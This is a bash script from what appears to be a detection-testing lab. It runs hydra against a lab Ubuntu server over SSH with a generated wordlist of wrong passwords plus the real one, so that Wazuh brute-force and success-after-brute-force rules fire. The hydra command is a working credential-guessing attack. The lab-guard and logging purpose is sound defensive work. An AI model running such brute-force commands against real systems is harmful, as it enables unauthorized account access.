#!/usr/bin/env bash
# Attack 1a - SSH password guessing (T1110.001) followed by a successful login (T1078)
# Target: Ubuntu server  -> expected Wazuh rules 100100 (R01) then 100101 (R02)
#
# The wordlist is generated fresh: N wrong passwords, then the real lab password
# last, so hydra "succeeds" and R02 (success after brute force) can be tested.
#
# Usage: ./02-ssh-bruteforce.sh <run-number> '<real lab password>'
set -euo pipefail
source "$(dirname "$0")/lab.env"
RUN="${1:-1}"
REAL_PASS="${2:-}"
TARGET="${3:-$UBUNTU_IP}"
WRONG=${WRONG:-20}
guard_target "$TARGET"
command -v hydra >/dev/null || { echo "hydra not installed: sudo apt install hydra"; exit 1; }

WL="$(mktemp)"
for i in $(seq 1 "$WRONG"); do echo "WrongPass${i}!"; done > "$WL"
if [ -n "$REAL_PASS" ]; then echo "$REAL_PASS" >> "$WL"; MODE="with success"; else MODE="failures only"; fi
echo "[*] Run $RUN: $WRONG wrong passwords ($MODE) for ${UBUNTU_USER}@${TARGET}"

RULES="100100"; [ -n "$REAL_PASS" ] && RULES="100100;100101"
log_attack "T01-run${RUN}" "SSH brute force" "T1110.001" "$RULES" "ubuntu-srv" "hydra ${WRONG} guesses ${MODE}"

# -t 4: four parallel tasks (sshd drops bursts above MaxStartups) ; -f: stop at first valid password
hydra -l "$UBUNTU_USER" -P "$WL" -t 4 -f -V "ssh://${TARGET}" || true
rm -f "$WL"

echo "[+] Done. Expect rule 100100, then 100101 if the last password was correct."
echo "    On Ubuntu: sudo grep -c 'Failed password' /var/log/auth.log"
